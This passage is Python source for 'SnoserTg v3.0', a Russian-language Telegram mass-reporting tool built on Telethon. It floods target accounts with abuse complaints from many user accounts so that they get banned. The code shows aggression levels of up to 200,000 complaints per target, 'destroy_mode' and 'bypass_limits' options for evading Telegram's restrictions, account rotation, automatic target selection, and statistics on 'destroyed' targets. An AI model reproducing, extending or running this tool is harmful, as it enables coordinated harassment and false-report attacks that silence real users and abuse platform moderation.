            'medium': '🟡 Умеренный риск, средняя скорость',
            'high': '🟠 Высокий риск, быстрая работа',
            'extreme': '🔴 Максимальный риск, гарантированный бан'
        }

        for level, desc in levels.items():
            print(f" {level}: {desc}")

        print("\nНастройки:")
        for key in ['destroy_mode', 'persistent_attack', 'bypass_limits']:
            status = "✅ ВКЛ" if self.config[key] else "❌ ВЫКЛ"
            print(f" {key}: {status}")

        print("\n1. 📈 Изменить уровень агрессии")
        print("2. ⚙️ Переключить режимы")
        print("3. 💾 Сохранить настройки")
        print("4. ↩️ Назад")

        choice = input("\nВыберите действие (1-4): ").strip()

        if choice == "1":
            await self.change_aggression_level()
        elif choice == "2":
            await self.toggle_modes()
        elif choice == "3":
            self.save_config()
        elif choice == "4":
            break
        else:
            print("❌ Неверный выбор!")

async def change_aggression_level(self):
    """Изменение уровня агрессии"""
    print("\n📈 ВЫБЕРИТЕ УРОВЕНЬ АГРЕССИИ:")

    levels = [
        ('low', '🟢 Минимальный', '5000', '10', '1'),
        ('medium', '🟡 Умеренный', '20000', '30', '2'),
        ('high', '🟠 Высокий', '50000', '50', '3'),
        ('extreme', '🔴 Максимальный', '200000', '100', '5')
    ]

    for level, name, max_complaints, concurrent_tasks, accounts_per_target in levels:
        current = " ← ТЕКУЩИЙ" if level == self.config['aggression_level'] else ""
        print(f"{level[0]}. {name}: {max_complaints} макс жалоб, "
              f"{concurrent_tasks} потоков, {accounts_per_target} аккаунтов{current}")

    choice = input("\nВыберите уровень (l/m/h/e): ").strip().lower()

    level_map = {'l': 'low', 'm': 'medium', 'h': 'high', 'e': 'extreme'}

    if choice in level_map:
        new_level = level_map[choice]

        # Обновляем конфигурацию в зависимости от уровня
        if new_level == 'low':
            self.config.update({
                'max_complaints_per_user': 5000,
                'max_concurrent_tasks': 10,
                'accounts_per_target': 1,
                'aggression_level': 'low'
            })
        elif new_level == 'medium':
            self.config.update({
'max_complaints_per_user': 20000,
                'max_concurrent_tasks': 30,
                'accounts_per_target': 2,
                'aggression_level': 'medium'
            })
        elif new_level == 'high':
            self.config.update({
                'max_complaints_per_user': 50000,
                'max_concurrent_tasks': 50,
                'accounts_per_target': 3,
                'aggression_level': 'high'
            })
        elif new_level == 'extreme':
            self.config.update({
                'max_complaints_per_user': 200000,
                'max_concurrent_tasks': 100,
                'accounts_per_target': 5,
                'aggression_level': 'extreme',
                'destroy_mode': True,
                'persistent_attack': True,
                'bypass_limits': True
            })

        print(f"✅ Уровень агрессии изменен на: {new_level.upper()}")
    else:
        print("❌ Неверный выбор!")

async def toggle_modes(self):
    """Переключение режимов"""
    print("\n⚙️ ПЕРЕКЛЮЧЕНИЕ РЕЖИМОВ")

    modes = [
        ('destroy_mode', 'Режим уничтожения', 'Гарантированный бан'),
        ('persistent_attack', 'Непрерывная атака', 'Атака до результата'),
        ('bypass_limits', 'Обход лимитов', 'Обход ограничений Telegram'),
        ('auto_rotate_accounts', 'Ротация аккаунтов', 'Автопереключение'),
        ('smart_targeting', 'Умный подбор целей', 'Автовыбор активных целей')
    ]

    for i, (key, name, desc) in enumerate(modes, 1):
        status = "✅ ВКЛ" if self.config[key] else "❌ ВЫКЛ"
        print(f"{i}. {name}: {status}")
        print(f" {desc}")

    try:
        choice = int(input("\nВыберите режим для переключения (1-5): ").strip()) - 1

        if 0 <= choice < len(modes):
            key, name, _ = modes[choice]
            self.config[key] = not self.config[key]

            status = "ВКЛЮЧЕН" if self.config[key] else "ВЫКЛЮЧЕН"
            print(f"✅ {name} {status}!")
        else:
            print("❌ Неверный выбор!")
    except ValueError:
        print("❌ Неверный ввод!")

def save_config(self):
    """Сохранение конфигурации"""
    try:
        with open('snoser_config.json', 'w', encoding='utf-8') as f:
            json.dump(self.config, f, ensure_ascii=False, indent=2)

        print("✅ Конфигурация сохранена в snoser_config.json")

    except Exception as e:
        print(f"❌ Ошибка сохранения: {e}")

def load_config(self):
    """Загрузка конфигурации"""
    try:
        if os.path.exists('snoser_config.json'):
            with open('snoser_config.json', 'r', encoding='utf-8') as f:
                loaded_config = json.load(f)

            # Обновляем только существующие ключи
            for key in self.config:
                if key in loaded_config:
                    self.config[key] = loaded_config[key]

            print("✅ Конфигурация загружена из snoser_config.json")

    except Exception as e:
        print(f"⚠️ Не удалось загрузить конфигурацию: {e}")

def show_detailed_stats(self):
    """Показать детальную статистику"""
    print("\n📊 ДЕТАЛЬНАЯ СТАТИСТИКА")
    print("="*50)

    # Статистика по аккаунтам
    self.db_cursor.execute('''
        SELECT
        COUNT(*) as total,
        SUM(CASE WHEN banned THEN 1 ELSE 0 END) as banned,
        SUM(complaints_count) as total_complaints,
        AVG(complaints_count) as avg_per_account
        FROM accounts
    ''')

    acc_stats = self.db_cursor.fetchone()

    # Статистика по целям
    self.db_cursor.execute('''
        SELECT
        COUNT(*) as total_targets,
        SUM(complaints_sent) as total_target_complaints,
        AVG(complaints_sent) as avg_per_target,
        SUM(CASE WHEN status = 'destroyed' THEN 1 ELSE 0 END) as destroyed
        FROM targets
    ''')

    target_stats = self.db_cursor.fetchone()
    self.db_cursor.execute('''
        SELECT
        COUNT(*) as total_attacks,
        SUM(complaints_sent) as log_complaints,
        SUM(CASE WHEN success THEN 1 ELSE 0 END) as successful_attacks,
        AVG(complaints_sent) as avg_complaints_per_attack
        FROM attack_logs
    ''')
log_stats = self.db_cursor.fetchone()

    print("\n👥 СТАТИСТИКА АККАУНТОВ:")
    print(f" Всего аккаунтов в базе: {acc_stats[0]}")
    print(f" Забанено аккаунтов: {acc_stats[1]}")
    print(f" Всего жалоб отправлено всеми аккаунтами: {acc_stats[2] or 0}")
    print(f" Среднее жалоб на аккаунт: {acc_stats[3]:.0f}")

    print("\n🎯 СТАТИСТИКА ЦЕЛЕЙ:")
    print(f" Всего целей в базе: {target_stats[0]}")
    print(f" Уничтожено целей: {target_stats[3]}")
    print(f" Всего жалоб на все цели: {target_stats[1] or 0}")
    print(f" Среднее жалоб на цель: {target_stats[2]:.0f}")

    print("\n📨 СТАТИСТИКА АТАК:")
    print(f" Всего атак залогировано: {log_stats[0]}")
    print(f" Успешных атак: {log_stats[2]}")
    print(f" Процент успеха: {log_stats[2]/log_stats[0]*100:.1f}%" if log_stats[0] > 0 else "N/A")
    print(f" Среднее жалоб за атаку: {log_stats[3]:.0f}")

    # Самые активные аккаунты
    print("\n🏆 ТОП-5 АККАУНТОВ ПО ЖАЛОБАМ:")
    self.db_cursor.execute('''
        SELECT phone, complaints_count
        FROM accounts
        WHERE banned = FALSE
        ORDER BY complaints_count DESC
        LIMIT 5
    ''')

    top_accounts = self.db_cursor.fetchall()
    for i, (phone, count) in enumerate(top_accounts, 1):
        print(f" {i}. {phone}: {count} жалоб")

    # Последние уничтоженные цели
    print("\n🕒 ПОСЛЕДНИЕ 5 УНИЧТОЖЕННЫХ ЦЕЛЕЙ:")
    self.db_cursor.execute('''
        SELECT username, complaints_sent, destruction_time
        FROM targets
        WHERE status = 'destroyed'
        ORDER BY destruction_time DESC
        LIMIT 5
    ''')

    recent_targets = self.db_cursor.fetchall()
    for target in recent_targets:
        time_ago = (datetime.now() - datetime.fromisoformat(target[2].replace('Z', '+00:00'))).total_seconds()
        print(f" @{target[0] or 'N/A'}: {target[1]} жалоб, {time_ago/3600:.1f} часов назад")

    input("\nНажмите Enter чтобы продолжить...")

async def run(self):
    """Основной метод запуска бота"""
    try:
        print("\n" + "="*60)
        print(" SnoserTg v3.0 Initializing...")
        print("="*60)

        # Загружаем конфигурацию
        self.load_config()

        # Загружаем аккаунты
        await self.load_accounts()

        if not self.active_accounts:
            print("\n⚠️ Нет активных аккаунтов!")
            print("Добавьте хотя бы один аккаунт для работы.")
            await self.add_account_menu()
            await self.load_accounts()

        if not self.active_accounts:
            print("❌ Не удалось загрузить аккаунты. Выход.")
            return

        # Запускаем интерактивное меню
        await self.interactive_menu()

    except KeyboardInterrupt:
        logger.info("\n⚠️ Работа прервана пользователем")
    except Exception as e:
        logger.error(f"❌ Критическая ошибка: {e}")
        import traceback
        traceback.print_exc()
    finally:
        # Отключаем все клиенты
        for account in self.active_accounts:
            try:
                await account['client'].disconnect()
            except:
                pass

        # Закрываем базу данных
        if hasattr(self, 'db_conn'):
            self.db_conn.close()

        logger.info("👋 SnoserTg завершил работу")

def quick_start():
    """Быстрый старт для ленивых"""
    print("\n" + "="*60)
    print(" 🚀 БЫСТРЫЙ СТАРТ SnoserTg v3.0")
    print("="*60)

    bot = UltraComplaintBot()

    # Пытаемся загрузить существующие аккаунты
    asyncio.run(bot.load_accounts())

    if not bot.active_accounts:
        print("\n📱 НЕТ СОХРАНЕННЫХ АККАУНТОВ")
        print("Добавьте свой первый аккаунт:")

        phone = input("\nВведите номер телефона (+79991234567): ").strip()
        if not phone.startswith('+'):
            phone = '+' + phone

        use_default = input(f"Использовать стандартные API ключи? (2040/{DEFAULT_API_HASH[:10]}...) (yes/NO): ").strip().lower()

        if use_default == 'no':
            api_id = input("API ID: ").strip()
            api_hash = input("API Hash: ").strip()

            if not api_id or not api_hash:
                api_id, api_hash = DEFAULT_API_ID, DEFAULT_API_HASH
        else:
            api_id, api_hash = DEFAULT_API_ID, DEFAULT_API_HASH

        print(f"\n🔐 Используются ключи:")
        print(f" API ID: {api_id}")
        print(f" API Hash: {api_hash[:15]}...")

        confirm = input("\nПродолжить? (yes/no): ").strip().lower()

        if confirm == 'yes':
            success = asyncio.run(bot.add_account(phone, api_id, api_hash))
            if success:
                print("✅ Аккаунт добавлен! Перезагружаем...")
                asyncio.run(bot.load_accounts())
            else:
                print("❌ Не удалось добавить аккаунт!")
                return
        else:
            print("❌ Отменено!")
            return

    # Автоматически запускаем режим массового уничтожения
    print("\n💀 АВТОМАТИЧЕСКИЙ РЕЖИМ УНИЧТОЖЕНИЯ")
    print("Бот будет автоматически искать и уничтожать цели")

    bot.is_running = True
    asyncio.run(bot.mass_destruction_mode())

def main():
    """Главная функция"""
    print("\n" + "="*60)
    print(" SnoserTg v3.0 - by MrFalid")
    print("="*60)
    print(" Ультра-агрессивный инструмент гарантированного")
    print(" уничтожения Telegram аккаунтов")
    print("="*60)

    print("\n🎯 ВЫБЕРИТЕ РЕЖИМ РАБОТЫ:")
    print("1. 🚀 Быстрый старт (автоматический режим)")
    print("2. ⚙️ Расширенный режим (полный контроль)")
    print("3. ❌ Выход")

    while True:
        choice = input("\nВыберите режим (1-3): ").strip()

        if choice == "1":
            quick_start()
            break
        elif choice == "2":
            bot = UltraComplaintBot()
            asyncio.run(bot.run())
            break
        elif choice == "3":
            print("👋 До свидания!")
            break
        else:
            print("❌ Неверный выбор!")
if __name__ == "__main__":
    # Проверка зависимостей
    try:
        import telethon
        import cryptography
    except ImportError:
        print("❌ Необходимо установить зависимости!")
        print("Установите командами:")
        print("pip install telethon cryptography")
        sys.exit(1)

    # Проверяем наличие файла с ключами
    if not os.path.exists('session_key.key'):
        print("🔑 Генерирую ключ шифрования сессий...")

    # Создаем необходимые директории
    os.makedirs('sessions', exist_ok=True)

    # Запуск
    main()
